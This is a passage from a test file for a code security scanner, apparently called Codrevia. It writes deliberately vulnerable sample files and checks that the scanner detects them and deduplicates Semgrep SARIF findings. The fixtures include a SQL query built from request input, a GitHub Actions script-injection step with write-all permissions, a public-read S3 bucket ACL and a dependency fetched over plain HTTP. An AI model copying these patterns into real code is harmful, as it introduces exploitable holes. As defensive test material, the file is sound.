    assert.ok(bundle.platformRuleFiles.includes(".github/instructions/devops/cicd-supply-chain.instructions.md"));
    const { systemPrompt } = buildReviewPrompt({
      detection: det,
      rules: bundle.text,
      ruleFiles: bundle.platformRuleFiles,
      pr: { title: "Security review", user: { login: "dev" }, body: null },
      diff: files[0].diff,
      companyName: "Codrevia",
      mode: "full-repo",
    });
    assert.match(systemPrompt, /Source-to-Sink Data Flow/);
    assert.match(systemPrompt, /BOLA\/IDOR/);
    assert.match(systemPrompt, /repository source files/i);
  });
});

describe("Mode A — Full-Repository Security Assessment & SARIF 2.1.0 correlation", () => {
  test("discovers repo, accounts for skipped files, scans all layers, ingests SARIF, and renders Markdown", () => {
    const repoDir = mkdtempSync(join(tmpdir(), "codrevia-full-repo-"));
    try {
      mkdirSync(join(repoDir, "src", "api"), { recursive: true });
      mkdirSync(join(repoDir, "node_modules", "ignored-pkg"), { recursive: true });
      mkdirSync(join(repoDir, ".github", "workflows"), { recursive: true });
      mkdirSync(join(repoDir, "infra"), { recursive: true });

      writeFileSync(
        join(repoDir, "package.json"),
        JSON.stringify({
          name: "sample-target",
          dependencies: { express: "*", unsafePkg: "http://insecure.example/pkg.tgz" },
        }, null, 2)
      );
      writeFileSync(
        join(repoDir, "src", "api", "users.ts"),
        [
          "export async function getUser(req: any, res: any, db: any) {",
          "  const rows = await db.query(`SELECT * FROM users WHERE id = '${req.params.id}'`);",
          "  return res.json(rows);",
          "}",
        ].join("\n")
      );
      writeFileSync(
        join(repoDir, "src", "api", "health.ts"),
        `export function health() { return { ok: true }; }\n`
      );
      writeFileSync(
        join(repoDir, ".github", "workflows", "release.yml"),
        `name: Release\npermissions: write-all\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo "\${{ github.event.pull_request.title }}"\n`
      );
      writeFileSync(
        join(repoDir, "infra", "s3.tf"),
        `resource "aws_s3_bucket_acl" "exports" {\n  acl = "public-read"\n}\n`
      );
      writeFileSync(join(repoDir, "node_modules", "ignored-pkg", "index.js"), `eval(x);\n`);
      writeFileSync(join(repoDir, "logo.png"), Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x00, 0x00]));

      const sarifPath = join(repoDir, "semgrep-output.sarif");
      const sarifDoc = {
        version: "2.1.0",
        runs: [
          {
            tool: {
              driver: {
                name: "Semgrep",
                rules: [
                  {
                    id: "javascript.express.sqli",
                    shortDescription: { text: "SQL injection in Express handler" },
                    properties: { tags: ["CWE-89", "A05:2025"], precision: "high" },
                  },
                  {
                    id: "javascript.express.bola",
                    shortDescription: { text: "Missing ownership check on user lookup" },
                    properties: { tags: ["CWE-639", "API1:2023"], precision: "medium" },
                  },
                ],
              },
            },
            results: [
              // Duplicate of Codrevia's own CWE-89 finding at src/api/users.ts:2 — must deduplicate!
              {
                ruleId: "javascript.express.sqli",
                level: "error",
                message: { text: "User input interpolated into SQL query" },
                locations: [{ physicalLocation: { artifactLocation: { uri: "src/api/users.ts" }, region: { startLine: 2 } } }],
              },
              // Additional SARIF-only finding — must be preserved!
              {
                ruleId: "javascript.express.bola",
                level: "warning",
                message: { text: "Endpoint returns user record without verifying ownership" },
                locations: [{ physicalLocation: { artifactLocation: { uri: "src/api/users.ts" }, region: { startLine: 1 } } }],
              },
            ],
          },
        ],
      };
      writeFileSync(sarifPath, JSON.stringify(sarifDoc));

      const report = assessRepository({
        targetDir: repoDir,
        codreviaRoot: process.cwd(),
        sarifFiles: [sarifPath],
      });

      assert.ok(report.inventory.scannedFiles >= 5);
      assert.ok(report.inventory.skippedFiles.some((s) => s.path === "node_modules/" && s.reason === "generated"));
      assert.ok(report.inventory.skippedFiles.some((s) => s.path === "logo.png" && s.reason === "binary"));
      assert.ok(report.detection.platforms.some((p) => p.name === "devops"));
      assert.ok(report.summary.duplicatesRemoved >= 1, "overlapping SARIF CWE-89 finding on same file:line must deduplicate");
      assert.ok(report.findings.some((f) => f.ruleId === "sec-sqli-js-template"));
      assert.ok(report.findings.some((f) => f.ruleId === "sec-cicd-gha-script-injection"));
      assert.ok(report.findings.some((f) => f.ruleId === "sec-iac-cloud-overpermissive"));
      assert.ok(report.findings.some((f) => f.ruleId === "dep-npm-missing-lockfile"));
      assert.ok(report.findings.some((f) => f.ruleId === "dep-insecure-http-url"));
      assert.ok(report.findings.some((f) => f.source === "sarif" && f.ruleId === "javascript.express.bola"));
      assert.ok(!report.findings.some((f) => f.file.includes("node_modules")), "generated dirs must never leak findings");

      const md = renderRepositoryAssessmentMarkdown(report);
      assert.match(md, /# Codrevia Full-Repository Security Assessment/);
      assert.match(md, /not.*probability of exploitation/i);
      assert.match(md, /Limitations & Unscanned Scope/);

      // Direct SARIF parser smoke check
      const parsedSarif = parseSarifFindings(JSON.stringify(sarifDoc), report.detection.platforms);
      assert.equal(parsedSarif.length, 2);
      assert.deepEqual(parsedSarif[0].cwe, ["CWE-89"]);
    } finally {
      rmSync(repoDir, { recursive: true, force: true });
    }
  });
});
